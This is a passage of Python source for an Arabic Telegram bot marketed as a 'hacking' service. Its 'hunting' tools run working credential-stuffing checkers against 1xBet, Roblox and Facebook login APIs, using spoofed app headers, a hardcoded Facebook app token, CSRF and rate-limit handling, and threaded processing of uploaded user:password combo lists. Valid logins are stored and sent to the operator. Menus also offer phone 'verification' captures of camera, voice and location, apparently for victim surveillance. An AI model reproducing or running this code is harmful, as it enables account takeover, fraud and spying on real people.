    "btn_ludo":       "Ludo King",
    "btn_front":      "🤳 تحقق الوجه",
    "btn_backphoto":  "📷 صورة الهوية",
    "btn_video":      "🎥 فيديو التحقق",
    "btn_voice":      "🎤 التحقق الصوتي",
    "btn_location":   "📍 تأكيد الموقع",
    "btn_devcheck":   "💻 فحص الجهاز",
    "btn_allverify":  "🌐 التحقق الكامل",
    "btn_admin":      "🛠 لوحة التحكم",
    "btn_lookup":     "🔍 البحث المتقدم",
}

BUTTON_GROUPS = {
    "🏠 القائمة الرئيسية": ["btn_hack", "btn_tiktok_check", "btn_hunt_xbet",
                            "btn_hunt_roblox", "btn_hunt_facebook", "btn_lookup",
                            "btn_orders", "btn_profile", "btn_invite",
                            "btn_daily", "btn_gift", "btn_dev", "btn_admin"],
    "🎯 أدوات الصيد":      ["btn_tiktok_check", "btn_hunt_xbet",
                            "btn_hunt_roblox", "btn_hunt_facebook"],
    "🕵️ قسم الاختراق":     ["btn_hack_phone", "btn_hack_apps", "btn_hack_games", "btn_back"],
    "📱 التطبيقات":        ["btn_instagram", "btn_tiktok", "btn_facebook",
                            "btn_twitter", "btn_snapchat"],
    "🎮 الألعاب":          ["btn_pubg", "btn_freefire", "btn_ludo"],
    "🖥 الهاتف":           ["btn_front", "btn_backphoto", "btn_video",
                            "btn_voice", "btn_location", "btn_devcheck", "btn_allverify"],
    "👑 الأدمن":            ["btn_admin"],
}

MENU_LAYOUT = {
    "main":  [("btn_hack", 2),
              ("btn_tiktok_check", 2),
              ("btn_hunt_xbet", 1), ("btn_hunt_roblox", 1),
              ("btn_hunt_facebook", 2),
              ("btn_lookup", 2),                # ✅ ظاهر للجميع
              ("btn_orders", 1), ("btn_profile", 1),
              ("btn_daily", 1), ("btn_invite", 1),
              ("btn_gift", 2),
              ("btn_dev", 2),
              ("btn_admin", 2)],
    "hack":  [("btn_hack_phone", 2), ("btn_hack_apps", 2),
              ("btn_hack_games", 2), ("btn_back", 2)],
    "phone": [("btn_front", 2), ("btn_backphoto", 2), ("btn_video", 2),
              ("btn_voice", 2), ("btn_location", 2), ("btn_devcheck", 2),
              ("btn_allverify", 2), ("btn_back", 2)],
    "apps":  [("btn_instagram", 1), ("btn_tiktok", 1), ("btn_facebook", 1),
              ("btn_twitter", 1), ("btn_snapchat", 1), ("btn_back", 2)],
    "games": [("btn_pubg", 1), ("btn_freefire", 1), ("btn_ludo", 1), ("btn_back", 2)],
}

MENU_NAMES = {
    "main":  "🏠 القائمة الرئيسية",
    "hack":  "🕵️ قسم الاختراق",
    "phone": "🖥 اختراق الهاتف",
    "apps":  "📱 اختراق التطبيقات",
    "games": "🎮 اختراق الألعاب",
}

MENU_ACTIONS = {
    "btn_hack":          ("cb", "menu_hack"),
    "btn_tiktok_check":  ("cb", "hunt:start:tiktok"),
    "btn_hunt_xbet":     ("cb", "hunt:start:xbet"),
    "btn_hunt_roblox":   ("cb", "hunt:start:roblox"),
    "btn_hunt_facebook": ("cb", "hunt:start:facebook"),
    "btn_lookup":        ("cb", "lookup:start"),
    "btn_hack_phone":    ("cb", "menu_devices"),
    "btn_hack_apps":     ("cb", "menu_apps"),
    "btn_hack_games":    ("cb", "menu_games"),
    "btn_orders":        ("cb", "menu_orders"),
    "btn_profile":       ("cb", "menu_profile"),
    "btn_invite":        ("cb", "menu_invite"),
    "btn_daily":         ("cb", "menu_daily"),
    "btn_gift":          ("cb", "menu_gift"),
    "btn_dev":           ("url", DEV_URL),
    "btn_admin":         ("cb", "admin_panel"),
    "btn_back":          ("back", ""),
    "btn_front":         ("cb", "svcreq:front_photo"),
    "btn_backphoto":     ("cb", "svcreq:back_photo"),
    "btn_video":         ("cb", "svcreq:video"),
    "btn_voice":         ("cb", "svcreq:voice"),
    "btn_location":      ("cb", "svcreq:location"),
    "btn_devcheck":      ("cb", "svcreq:device"),
    "btn_allverify":     ("cb", "svcreq:all"),
    "btn_instagram":     ("cb", "svc:instagram"),
    "btn_tiktok":        ("cb", "svc:tiktok"),
    "btn_facebook":      ("cb", "svc:facebook"),
    "btn_twitter":       ("cb", "svc:twitter"),
    "btn_snapchat":      ("cb", "svc:snapchat"),
    "btn_pubg":          ("cb", "svc:pubg"),
    "btn_freefire":      ("cb", "svc:freefire"),
    "btn_ludo":          ("cb", "svc:ludo"),
}

TEXT_KEYS = {
    "welcome_main": "🏠 الترحيب الرئيسي",
    "welcome_apps": "📱 ترحيب التطبيقات",
    "welcome_games": "🎮 ترحيب الألعاب",
    "welcome_cash": "🖥 ترحيب قسم الهاتف",
    "text_hack": "🕵️ نص قسم الاختراق",
    "text_cash": "🖥 نص قسم الهاتف",
    "text_info": "ℹ️ نص المعلومات",
    "text_profile": "👤 نص الملف الشخصي",
    "text_orders_title": "📦 عنوان الطلبات",
    "text_orders_empty": "📦 لا توجد طلبات",
    "text_order_item": "📦 قالب الطلب",
    "text_captcha": "🔐 الكابتشا",
    "text_force_sub": "🔒 الاشتراك",
    "text_captcha_ok": "✅ نجاح التحقق",
    "text_daily": "🎁 الهدية اليومية",
    "text_daily_wait": "⏳ انتظار الهدية",
    "text_daily_ok": "🎉 نجاح الهدية",
    "text_invite": "👥 الدعوات",
    "text_hours_pick": "🕒 اختيار المدة",
    "text_no_points": "❌ نقاط غير كافية",
    "text_link_ready": "🔗 الرابط الجاهز",
    "text_gift_code": "🎫 كود الهدية",
    "text_gift_ok": "🎉 نجاح الكود",
    "text_gift_bad": "❌ كود خاطئ",
    "text_gift_used": "❌ كود مستخدم",
    "text_gift_expired": "❌ كود منتهي",
    "text_link_removed": "⏰ تم إنهاء الموقع",
    "text_bad_content": "🚫 رسالة المحتوى غير اللائق",
    "text_premium_only": "⭐ رسالة المميزين فقط",
    "text_hunt_tiktok": "🔗 نص فحص تيك توك",
    "text_hunt_xbet": "🎯 نص صيد 1xBet",
    "text_hunt_roblox": "🎯 نص صيد روبلوكس",
    "text_hunt_facebook": "🎯 نص صيد فيسبوك",
    "text_hunt_ask": "📝 طلب الحسابات للصيد",
    "text_tiktok_ask": "📝 طلب يوزر تيك توك",
    "text_lookup_start": "🔍 نص البحث المتقدم",
    "text_lookup_wait":  "⏳ نص انتظار البحث",
    "text_lookup_ok":    "✅ نص نجاح البحث",
    "text_lookup_no":    "❌ نص عدم وجود نتائج",
    "text_lookup_err":   "⚠️ نص خطأ البحث",
}

TEXT_GROUPS = {
    "🏠 ترحيبات": ["welcome_main", "welcome_apps", "welcome_games", "welcome_cash"],
    "🕵️ الأقسام": ["text_hack", "text_cash", "text_info", "text_profile"],
    "🎯 أدوات الصيد": ["text_hunt_tiktok", "text_hunt_xbet", "text_hunt_roblox",
                       "text_hunt_facebook", "text_hunt_ask", "text_tiktok_ask"],
    "📦 الطلبات": ["text_orders_title", "text_orders_empty", "text_order_item"],
    "🔐 النظام":  ["text_captcha", "text_force_sub", "text_captcha_ok",
                   "text_bad_content", "text_premium_only"],
    "🎁 النقاط":  ["text_daily", "text_daily_wait", "text_daily_ok",
                   "text_invite", "text_hours_pick", "text_no_points", "text_link_ready"],
    "🎫 الأكواد": ["text_gift_code", "text_gift_ok", "text_gift_bad",
                   "text_gift_used", "text_gift_expired", "text_link_removed"],
    "🔍 البحث المتقدم": ["text_lookup_start", "text_lookup_wait",
                         "text_lookup_ok", "text_lookup_no", "text_lookup_err"],
}


def get_btn(key):
    r = db_one("SELECT text FROM buttons WHERE key=?", (key,))
    if r and r["text"]: return r["text"]
    if key in DEFAULT_BUTTONS:
        db_write("INSERT OR IGNORE INTO buttons(key,text,visible) VALUES(?,?,1)", (key, DEFAULT_BUTTONS[key]))
        return DEFAULT_BUTTONS[key]
    return key


def set_btn(key, text):
    db_write("INSERT INTO buttons(key,text,visible) VALUES(?,?,1) ON CONFLICT(key) DO UPDATE SET text=excluded.text",
             (key, text))


def get_btn_visible(key):
    r = db_one("SELECT visible FROM buttons WHERE key=?", (key,))
    return bool(r["visible"]) if r else True


def get_btn_style(key):
    r = db_one("SELECT style FROM buttons WHERE key=?", (key,))
    return r["style"] if r and r["style"] else ""


def set_btn_style(key, style):
    db_write("UPDATE buttons SET style=? WHERE key=?", (style, key))


def get_btn_icon(key):
    r = db_one("SELECT icon_custom_emoji_id FROM buttons WHERE key=?", (key,))
    return r["icon_custom_emoji_id"] if r and r["icon_custom_emoji_id"] else ""


def set_btn_icon(key, icon_id):
    db_write("UPDATE buttons SET icon_custom_emoji_id=? WHERE key=?", (icon_id, key))


def get_btn_width(key, default=2):
    try:
        v = int(get_setting(f"btn_w_{key}", str(default)))
        return v if v in (1, 2) else default
    except Exception:
        return default


def is_owner_only(key):
    return get_setting(f"btn_owner_{key}", "0") == "1"


def set_owner_only(key, enabled):
    set_setting(f"btn_owner_{key}", "1" if enabled else "0")


def is_admin(uid):
    if uid == OWNER_ID: return True
    return bool(db_one("SELECT 1 FROM admins WHERE telegram_id=?", (uid,)))


def is_premium(uid):
    if uid == OWNER_ID: return True
    if is_admin(uid): return True
    return bool(db_one("SELECT 1 FROM premium_users WHERE telegram_id=?", (uid,)))


def add_premium(uid, added_by=None):
    db_write("""INSERT OR IGNORE INTO premium_users(telegram_id, added_by, added_at)
                VALUES(?,?,?)""",
             (uid, added_by or OWNER_ID, now_str()))


def del_premium(uid):
    db_write("DELETE FROM premium_users WHERE telegram_id=?", (uid,))


def get_premium_users():
    return db_all("SELECT * FROM premium_users ORDER BY added_at DESC")


OBSOLETE_SETTINGS = [
    "osint_cost", "text_osint_welcome", "text_osint_prompt", "text_osint_processing",
    "text_osint_result", "text_osint_not_found", "text_osint_no_points", "text_osint_error",
]
OBSOLETE_BUTTONS = ["btn_osint", "btn_confirm", "btn_cancel_osint",
                    "btn_devices", "btn_apps", "btn_games"]


def purge_obsolete():
    for k in OBSOLETE_SETTINGS:
        db_write("DELETE FROM settings WHERE key=?", (k,))
    for k in OBSOLETE_BUTTONS:
        db_write("DELETE FROM buttons WHERE key=?", (k,))
    db_write("DELETE FROM settings WHERE key LIKE 'await_osint%'")


def init_defaults():
    for k, v in DEFAULT_SETTINGS.items():
        db_write("INSERT OR IGNORE INTO settings(key,value) VALUES(?,?)", (k, v))
    for k, v in DEFAULT_BUTTONS.items():
        db_write("INSERT OR IGNORE INTO buttons(key,text,visible) VALUES(?,?,1)", (k, v))
    purge_obsolete()


init_defaults()

# ============================================================
#  محرك تيك توك (Telethon في خيط مستقل)
# ============================================================

class TikTokEngine:
    def __init__(self):
        self.loop = None
        self.client = None
        self.ready = False
        self.waiters = {}

    def start(self):
        if not TELETHON_AVAILABLE:
            print("[TikTok] Telethon غير متوفر — تعطيل الأداة")
            return
        threading.Thread(target=self._run, daemon=True).start()

    def _run(self):
        self.loop = asyncio.new_event_loop()
        asyncio.set_event_loop(self.loop)
        try:
            self.loop.run_until_complete(self._boot())
            self.loop.run_forever()
        except Exception as e:
            print("[TikTok] engine:", e)

    async def _boot(self):
        try:
            self.client = TelegramClient(
                StringSession(TIKTOK_SESSION), TIKTOK_API_ID, TIKTOK_API_HASH,
                connection_retries=10, retry_delay=3)
            await self.client.connect()
            if not await self.client.is_user_authorized():
                print("[TikTok] جلسة المستخدم غير صالحة!")
                return
            me = await self.client.get_me()
            print(f"[TikTok] الحساب: {me.first_name} ({me.id})")
            await self._join()
            self.client.add_event_handler(self._on_group,
                                          events.NewMessage(chats=TIKTOK_SOURCE))
            self.ready = True
            print("[TikTok] المحرك جاهز ✅")
        except Exception as e:
            print("[TikTok] boot:", e)

    async def _join(self):
        try:
            return await self.client.get_entity(TIKTOK_GROUP)
        except Exception:
            try:
                h = TIKTOK_GROUP.split('/')[-1].replace('+', '')
                try:
                    await self.client(ImportChatInviteRequest(h))
                except UserAlreadyParticipantError:
                    pass
                return await self.client.get_entity(TIKTOK_GROUP)
            except Exception as e:
                print("[TikTok] join:", e)
                return None

    async def _on_group(self, event):
        rid = event.message.reply_to_msg_id
        if rid and rid in self.waiters:
            fut = self.waiters[rid]
            if not fut.done():
                fut.set_result(event.message.message or '')
                return
        txt = event.message.message or ''
        if 'Account status' in txt:
            for _, fut in list(self.waiters.items()):
                if not fut.done():
                    fut.set_result(txt)
                    break

    @staticmethod
    def _clean(text):
        out = []
        for ln in (text or "").splitlines():
            if re.search(r'X\s*nine\s*related', ln, re.IGNORECASE):
                out.append(TIKTOK_REPLACEMENT)
            else:
                out.append(ln)
        return "\n".join(out)

    async def _check(self, username, timeout=TIKTOK_TIMEOUT):
        username = username.lstrip('@').strip()
        entity = await self._join()
        if not entity:
            return "❌ البوت لا يستطيع الوصول للكروب."
        try:
            await asyncio.sleep(1.0)
            sent = await self.client.send_message(entity, f"/check {username}")
            fut = self.loop.create_future()
            self.waiters[sent.id] = fut
            try:
                reply = await asyncio.wait_for(fut, timeout=timeout)
                return self._clean(reply)
            except asyncio.TimeoutError:
                return None
            finally:
                self.waiters.pop(sent.id, None)
        except Exception as e:
            return f"❌ خطأ أثناء الفحص: {e}"

    def check(self, username, timeout=TIKTOK_TIMEOUT):
        if not self.ready or not self.loop:
            return "❌ محرك تيك توك غير جاهز حالياً، حاول لاحقاً."
        try:
            fut = asyncio.run_coroutine_threadsafe(self._check(username, timeout), self.loop)
            return fut.result(timeout=timeout + 25)
        except Exception as e:
            print("[TikTok] check:", e)
            return None


TIKTOK = TikTokEngine()

# ============================================================
#  محركات الصيد
# ============================================================

def split_combo(line):
    for sep in (":", "|", ",", ";"):
        if sep in line:
            p = line.split(sep, 1)
            u, pw = p[0].strip(), p[1].strip()
            if u and pw: return u, pw
    return None


# ---------- 1xBet ----------
def xbet_guid():
    return ''.join(random.choice('0123456789abcdef') for _ in range(16)) + "_2"


def xbet_encrypt(password, time_val):
    rev = str(time_val)[::-1]
    md5 = hashlib.md5(rev.encode()).digest()
    pb = password.encode()
    res = bytearray(len(pb))
    for i in range(len(pb)):
        res[i] = pb[i] ^ md5[i % len(md5)]
    return base64.b64encode(res).decode()


def xbet_check(email, password):
    try:
        tv = int(time.time()) + 5
        enc = xbet_encrypt(password, tv)
        payload = json.dumps({
            "Answer": "", "AppGuid": xbet_guid(), "Date": str(tv),
            "Language": "en_GB", "Login": email, "OS": "Android", "OSVersion": "10",
            "Partner": 1, "Password": enc, "QrCode": None,
            "Version": "1xBet-ma v.251.0.2", "Whence": 22
        })
        headers = {
            'User-Agent': "org.xbet.client.ma-user-agent/1xbet_ma-v251.0.2",
            'Content-Type': "application/json", 'x-language': "en_GB",
            'x-whence': "22", 'x-referral': "1", 'x-group': "2527",
            'x-bundleid': "org.xbet.client.ma", 'x-fcountry': "125",
            'version': "1xbet_ma-v251.0.2",
            'x-devicemanufacturer': "Apple", 'x-devicemodel': "IPhone X (Global)"
        }
        r = requests.post("https://api.ma-1xbet.com/UserAuth/Auth",
                          params={'v': "5.0"}, data=payload,
                          headers=headers, timeout=30)
        try:
            data = r.json()
        except Exception:
            return {"status": "other", "info": "استجابة غير JSON"}
        if r.status_code == 200 and data.get("Success") is True:
            uid = data.get("Value", {}).get("UserData", {}).get("UserId", "?")
            return {"status": "hit", "info": f"UserID: {uid}"}
        msg = data.get("Message") or data.get("Error") or "بيانات خاطئة"
        return {"status": "bad", "info": str(msg)[:200]}
    except requests.exceptions.Timeout:
        return {"status": "other", "info": "انتهاء وقت ⏱"}
    except Exception as e:
        return {"status": "other", "info": str(e)[:150]}


# ---------- Roblox ----------
ROBLOX_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
             "(KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36")


def roblox_session():
    s = requests.Session()
    headers = {
        "accept": "application/json, text/plain, */*",
        "content-type": "application/json;charset=UTF-8",
        "origin": "https://www.roblox.com",
        "referer": "https://www.roblox.com/",
        "user-agent": ROBLOX_UA,
        "x-csrf-token": "",
    }
    try:
        r = s.get("https://www.roblox.com/login",
                  headers={"user-agent": ROBLOX_UA}, timeout=10)
        t = r.headers.get("x-csrf-token")
        if t: headers["x-csrf-token"] = t
    except Exception:
        pass
    return s, headers


def roblox_robux(session):
    try:
        me = session.get("https://users.roblox.com/v1/users/authenticated", timeout=10)
        if me.status_code != 200: return "?"
        uid = me.json().get("id")
        if not uid: return "?"
        r = session.get(f"https://economy.roblox.com/v1/users/{uid}/currency", timeout=10)
        if r.status_code == 200:
            v = r.json().get("robux")
            return str(v) if v is not None else "0"
    except Exception:
        pass
    return "?"


def roblox_check(username, password):
    session, headers = roblox_session()
    resp = None
    for attempt in range(3):
        try:
            resp = session.post("https://auth.roblox.com/v2/login",
                                params={"urlLocale": "en_us"}, headers=headers,
                                json={"ctype": "Username", "cvalue": username,
                                      "password": password}, timeout=15)
        except Exception:
            if attempt < 2:
                time.sleep(3); continue
            return {"status": "other", "info": "خطأ شبكة"}
        csrf = resp.headers.get("x-csrf-token")
        if resp.status_code == 403 and csrf and csrf != headers.get("x-csrf-token"):
            headers["x-csrf-token"] = csrf; continue
        if resp.status_code == 429 and attempt < 2:
            time.sleep(10); continue
        break
    if resp is None:
        return {"status": "other", "info": "لا استجابة"}
    try:
        data = resp.json()
    except Exception:
        return {"status": "other", "info": "غير JSON"}
    errors = data.get("errors") if isinstance(data.get("errors"), list) else []
    codes = {e.get("code") for e in errors if isinstance(e, dict)}
    etext = " ".join(f"{e.get('code','')} {e.get('message','')}".lower()
                     for e in errors if isinstance(e, dict))
    raw = f"{resp.text.lower()} {etext}"
    user_obj = data.get("user") if isinstance(data.get("user"), dict) else {}
    if resp.status_code == 200 and user_obj.get("id"):
        robux = roblox_robux(session)
        return {"status": "hit", "info": f"ID: {user_obj.get('id')} | Robux: {robux}"}
    for p in ("account has been moderated", "your account has been banned",
              "account suspended", "account has been terminated"):
        if p in raw:
            return {"status": "hit", "info": "🚫 الحساب محظور (البيانات صحيحة)"}
    bad = ("incorrect username or password", "invalid username or password")
    if resp.status_code in (400, 401) and (1 in codes or any(p in etext for p in bad)):
        return {"status": "bad", "info": "بيانات خاطئة"}
    return {"status": "other", "info": "استجابة غير معروفة"}


# ---------- Facebook ----------
def fb_ua():
    return random.choice([
        f"Dalvik/2.1.0 (Linux; U; Android {random.randint(8,14)}.0.0; SM-A{random.randint(100,999)}F) [FBAN/Orca-Android;FBAV/{random.randint(200,500)}.0.0]",
        f"Mozilla/5.0 (Linux; Android {random.randint(8,14)}; wv) AppleWebKit/537.36 [FBAN/EMA;FBAV/434.0.0.2.99]"
    ])


def facebook_check(email, password):
    try:
        session = requests.Session()
        device_id = str(uuid.uuid4())
        data = {
            'adid': device_id, 'email': email, 'password': password,
            'cpl': 'true', 'credentials_type': 'device_based_login_password',
            'source': 'device_based_login', 'error_detail_type': 'button_with_disabled',
            'format': 'json', 'generate_session_cookies': '1',
            'generate_analytics_claim': '1', 'generate_machine_id': '1',
            "family_device_id": str(uuid.uuid4()), "advertiser_id": str(uuid.uuid4()),
            "locale": "en_US", "client_country_code": "US",
            "device_id": device_id, "method": "auth.login",
            "api_key": "882a8490361da98702bf97a021ddc14d",
            "fb_api_req_friendly_name": "authenticate",
            "fb_api_caller_class": "com.facebook.account.login.protocol.Fb4aAuthHandler"
        }
        headers = {
            'content-type': 'application/x-www-form-urlencoded',
            'Host': 'graph.facebook.com',
            'Authorization': 'OAuth 350685531728|62f8ce9f74b12f84c123cc23437a4a32',
            'user-agent': fb_ua(),
            'x-fb-http-engine': 'Liger'
        }
        r = session.post("https://b-api.facebook.com/auth/login",
                         data=data, headers=headers, timeout=15)
        try:
            result = r.json()
        except Exception:
            low = r.text.lower()
            if "checkpoint" in low or "two_factor" in low:
                return {"status": "other", "info": "🔐 2FA / Checkpoint"}
            return {"status": "bad", "info": "استجابة غير JSON"}
        if "access_token" in result:
            return {"status": "hit", "info": f"UID: {result.get('uid','?')}"}
        if "www.facebook.com" in str(result.get("error", {}).get("message", "")):
            return {"status": "hit", "info": "تسجيل دخول مقبول"}
        low = str(result).lower()
        if "checkpoint" in low or "two_factor" in low:
            return {"status": "other", "info": "🔐 2FA / Checkpoint"}
        return {"status": "bad", "info": "بيانات خاطئة"}
    except Exception as e:
        return {"status": "other", "info": str(e)[:150]}

# ============================================================
#  إدارة مهام الصيد
# ============================================================

HUNT_JOBS = {}
HUNT_LOCK = threading.RLock()


def parse_combos(content, tool):
    out, seen = [], set()
    for ln in (content or "").splitlines():
        ln = ln.strip()
        if not ln or ln.startswith("#"): continue
        if tool == "tiktok":
            u = ln.lstrip("@").strip()
            if " " in u or len(u) < 2: continue
            k = u.lower()
            if k in seen: continue
            seen.add(k); out.append(u)
        else:
            if not split_combo(ln): continue
            k = ln.lower()
            if k in seen: continue
            seen.add(k); out.append(ln)
    return out


def hunt_single(tool, combo):
    try:
        if tool == "tiktok":
            res = TIKTOK.check(combo)
            if res is None:
                return {"status": "other", "target": combo, "secret": "", "info": "⏱ لا يوجد رد"}
            if res.startswith("❌"):
                return {"status": "other", "target": combo, "secret": "", "info": res[:400]}
            return {"status": "hit", "target": combo, "secret": "", "info": res[:3000]}
        parts = split_combo(combo)
        if not parts:
            return {"status": "other", "target": combo, "secret": "", "info": "صيغة خاطئة"}
        user, pwd = parts
        if tool == "xbet":
            r = xbet_check(user, pwd)
        elif tool == "roblox":
            r = roblox_check(user, pwd)
        elif tool == "facebook":
            r = facebook_check(user, pwd)
        else:
            return {"status": "other", "target": combo, "secret": "", "info": "أداة غير معروفة"}
        return {"status": r["status"], "target": user, "secret": pwd,
                "info": r.get("info", "")}
    except Exception as e:
        return {"status": "other", "target": combo, "secret": "", "info": str(e)[:150]}


def hunt_save_hit(uid, tool, target, secret, info):
    db_write("""INSERT INTO hunt_hits(telegram_id, tool, target, secret, info, created_at)
                VALUES(?,?,?,?,?,?)""",
             (uid, tool, target, secret or "", (info or "")[:2000], now_str()))


def hunt_progress_text(job):
    cfg = HUNT_TOOLS[job["tool"]]
    total = job["total"] or 1
    pct = int(job["checked"] * 100 / total)
    bar = "█" * (pct // 10) + "░" * (10 - pct // 10)
    elapsed = int(time.time() - job["started"])
    return (f"{cfg['emoji']} <b>{cfg['name']}</b>\n\n"
            f"📊 التقدم: <b>{job['checked']}/{job['total']}</b>\n"
            f"{bar} {pct}%\n\n"
            f"✅ ناجحة: <b>{job['hits']}</b>\n"
            f"❌ فاشلة: <b>{job['bad']}</b>\n"
            f"⚠️ أخرى: <b>{job['other']}</b>\n"
            f"⏱ {elapsed}s" + ("\n\n🏁 <b>انتهى الصيد</b>" if job["done"] else "\n\n⏳ جاري الصيد..."))


def hunt_hit_text(tool, res):
    cfg = HUNT_TOOLS[tool]
    txt = f"🎯 <b>صيد جديد — {cfg['name']}</b>\n\n"
    txt += f"🎯 الهدف: <code>{escape(res['target'])}</code>\n"
    if res.get("secret"):
        txt += f"🔑 السر: <code>{escape(res['secret'])}</code>\n"
    if res.get("info"):
        txt += f"\n📄 <b>التفاصيل:</b>\n<code>{escape(res['info'][:1500])}</code>"
    return txt[:4000]


def hunt_final_text(job):
    cfg = HUNT_TOOLS[job["tool"]]
    return (f"🏁 <b>انتهى الصيد — {cfg['name']}</b>\n\n"
            f"📊 الإجمالي: <b>{job['total']}</b>\n"
            f"✅ ناجحة: <b>{job['hits']}</b>\n"
            f"❌ فاشلة: <b>{job['bad']}</b>\n"
            f"⚠️ أخرى: <b>{job['other']}</b>\n"
            f"⏱ المدة: <b>{int(time.time()-job['started'])}s</b>")


def hunt_worker(jid):
    job = HUNT_JOBS.get(jid)
    if not job: return
    uid, tool = job["user_id"], job["tool"]
    cfg = HUNT_TOOLS[tool]
    combos = job["combos"]
    job["msg_id"] = tg_send(uid, hunt_progress_text(job))
    last_edit = 0.0
    try:
        workers = max(1, int(cfg.get("workers", 3)))
        with ThreadPoolExecutor(max_workers=workers) as ex:
            futs = [ex.submit(hunt_single, tool, c) for c in combos]
            for fut in as_completed(futs):
                try:
                    res = fut.result()
                except Exception as e:
                    res = {"status": "other", "target": "", "secret": "", "info": str(e)}
                with HUNT_LOCK:
                    job["checked"] += 1
                    if res["status"] == "hit":
                        job["hits"] += 1
                    elif res["status"] == "bad":
                        job["bad"] += 1
                    else:
                        job["other"] += 1
                if res["status"] == "hit":
                    try:
                        hunt_save_hit(uid, tool, res["target"], res.get("secret", ""), res.get("info", ""))
                        tg_send(uid, hunt_hit_text(tool, res))
                    except Exception as e:
                        print("hit send:", e)
                    if tool == "tiktok":
                        try:
                            if get_points(uid) >= TIKTOK_COST:
                                spend_points(uid, TIKTOK_COST)
                        except Exception:
                            pass
                nw = time.time()
                if job.get("msg_id") and (nw - last_edit) >= 3:
                    last_edit = nw
                    try: tg_edit(uid, job["msg_id"], hunt_progress_text(job))
                    except Exception: pass
    except Exception as e:
        print("hunt_worker:", e)
    with HUNT_LOCK:
        job["done"] = True
    if job.get("msg_id"):
        try: tg_edit(uid, job["msg_id"], hunt_progress_text(job))
        except Exception: pass
    try: tg_send(uid, hunt_final_text(job))
    except Exception: pass
    HUNT_JOBS.pop(jid, None)


def hunt_start_job(uid, tool, combos):
    jid = secrets.token_hex(4)
    HUNT_JOBS[jid] = {
        "user_id": uid, "tool": tool, "combos": combos,
        "total": len(combos), "checked": 0, "hits": 0,
        "bad": 0, "other": 0, "started": time.time(),
        "done": False, "msg_id": None,
    }
    threading.Thread(target=hunt_worker, args=(jid,), daemon=True).start()
    return jid


def hunt_user_stats(uid, tool):
    r = db_one("SELECT COUNT(*) c FROM hunt_hits WHERE telegram_id=? AND tool=?", (uid, tool))
    g = db_one("SELECT COUNT(*) c FROM hunt_hits WHERE tool=?", (tool,))
    return (r["c"] if r else 0), (g["c"] if g else 0)


def tg_download_file(file_id, timeout=30):
    try:
        r = tg_api("getFile", {"file_id": file_id})
        if not r.get("ok"): return None
        path = r["result"].get("file_path", "")
        if not path: return None
        resp = SESSION.get(f"https://api.telegram.org/file/bot{BOT_TOKEN}/{path}", timeout=timeout)
        if resp.status_code == 200: return resp.text
    except Exception as e:
        print("download:", e)
    return None


# ============================================================
#  ✨ معالج الملفات (جديد) — لاستقبال .txt في الصيد
# ============================================================

def extract_document_text(msg, timeout=60):
    """يستخرج نص من document (.txt) في رسالة تلغرام."""
    doc = msg.get("document")
    if not doc:
        return None
    mime = (doc.get("mime_type") or "").lower()
    fname = (doc.get("file_name") or "").lower()
    is_txt = ("text" in mime) or fname.endswith(".txt") or fname.endswith(".csv")
    if not is_txt:
        return None
    file_id = doc.get("file_id")
    if not file_id:
        return None
    size = doc.get("file_size", 0)
    if size and size > 5 * 1024 * 1024:  # 5MB max
        return None
    content = tg_download_file(file_id, timeout=timeout)
    return content


def handle_hunt_input(cid, fname, uname, text, msg):
    """معالج موحد لمدخلات الصيد (نص + ملف)."""
    hunt_tool = get_setting(f"hunt_await_{cid}", "")
    if not hunt_tool:
        return False
    set_setting(f"hunt_await_{cid}", "")

    # ===== TikTok =====
    if hunt_tool == "tiktok":
        if get_points(cid) < TIKTOK_COST:
            tg_send(cid, "❌ تحتاج نقطة واحدة على الأقل")
            return True
        combos = parse_combos(text, "tiktok") if text else []
        if not combos:
            tg_send(cid, "❌ يوزر غير صالح")
            return True
        res = hunt_single("tiktok", combos[0])
        if res["status"] == "hit":
            hunt_save_hit(cid, "tiktok", res["target"], "", res.get("info", ""))
            tg_send(cid, hunt_hit_text("tiktok", res))
            spend_points(cid, TIKTOK_COST)
        else:
            tg_send(cid, f"❌ <b>فشل الفحص</b>\n\n<code>{escape(res.get('info','')[:1500])}</code>")
        return True

    # ===== أدوات صيد أخرى =====
    cfg = HUNT_TOOLS.get(hunt_tool)
    if not cfg:
        return True
    if cfg["premium"] and not is_premium(cid):
        tg_send(cid, render_text(get_setting("text_premium_only")))
        return True

    content = text or ""
    # ✅ إذا ما فيه نص → جرّب ملف
    if not content:
        doc_content = extract_document_text(msg)
        if doc_content:
            content = doc_content
        else:
            if msg.get("document"):
                tg_send(cid, "❌ الملف غير مدعوم. أرسل <b>.txt</b> فقط")
                return True
            tg_send(cid, "❌ لم يتم استلام أي محتوى")
            return True

    combos = parse_combos(content, hunt_tool)
    if not combos:
        tg_send(cid, "❌ صيغة خاطئة\n\nأرسل: <code>user:password</code>\nأو ملف .txt")
        return True

    if len(combos) > MAX_HUNT_LINES:
        combos = combos[:MAX_HUNT_LINES]
        tg_send(cid, f"⚠️ تم قص القائمة إلى <b>{MAX_HUNT_LINES}</b> حساب (الحد الأقصى)")

    tg_send(cid, f"✅ <b>تم استلام {len(combos)} حساب</b>\n\n⏳ جاري بدء الصيد...")
    hunt_start_job(cid, hunt_tool, combos)
    return True
    
# ============================================================
#  فحص الصور
# ============================================================

_nude_detector = None


def get_nude_detector():
    global _nude_detector
    if _nude_detector is None:
        try:
            from nudenet import NudeDetector
            _nude_detector = NudeDetector()
        except Exception as e:
            print("NudeDetector load error:", e)
    return _nude_detector


def check_image_nsfw(image_bytes):
    try:
        det = get_nude_detector()
        if not det: return False, ""
        tmp_path = f"/tmp/scan_{secrets.token_hex(4)}.jpg"
        with open(tmp_path, "wb") as f:
            f.write(image_bytes)
        try:
            results = det.detect(tmp_path)
            nsfw_classes = {
                "FEMALE_GENITALIA_EXPOSED": "عضو أنثوي مكشوف",
                "MALE_GENITALIA_EXPOSED": "عضو ذكري مكشوف",
                "FEMALE_BREAST_EXPOSED": "صدر أنثوي مكشوف",
                "BUTTOCKS_EXPOSED": "مؤخرة مكشوفة",
                "ANUS_EXPOSED": "منطقة حساسة مكشوفة",
            }
            for item in results:
                cls = item.get("class", "")
                score = item.get("score", 0)
                if cls in nsfw_classes and score > 0.5:
                    return True, f"{nsfw_classes[cls]} ({int(score*100)}%)"
            susp = sum(1 for i in results if i.get("score", 0) > 0.4 and i.get("class", "") in nsfw_classes)
            if susp >= 2: return True, "محتوى مشبوه"
            return False, ""
        finally:
            try: os.remove(tmp_path)
            except: pass
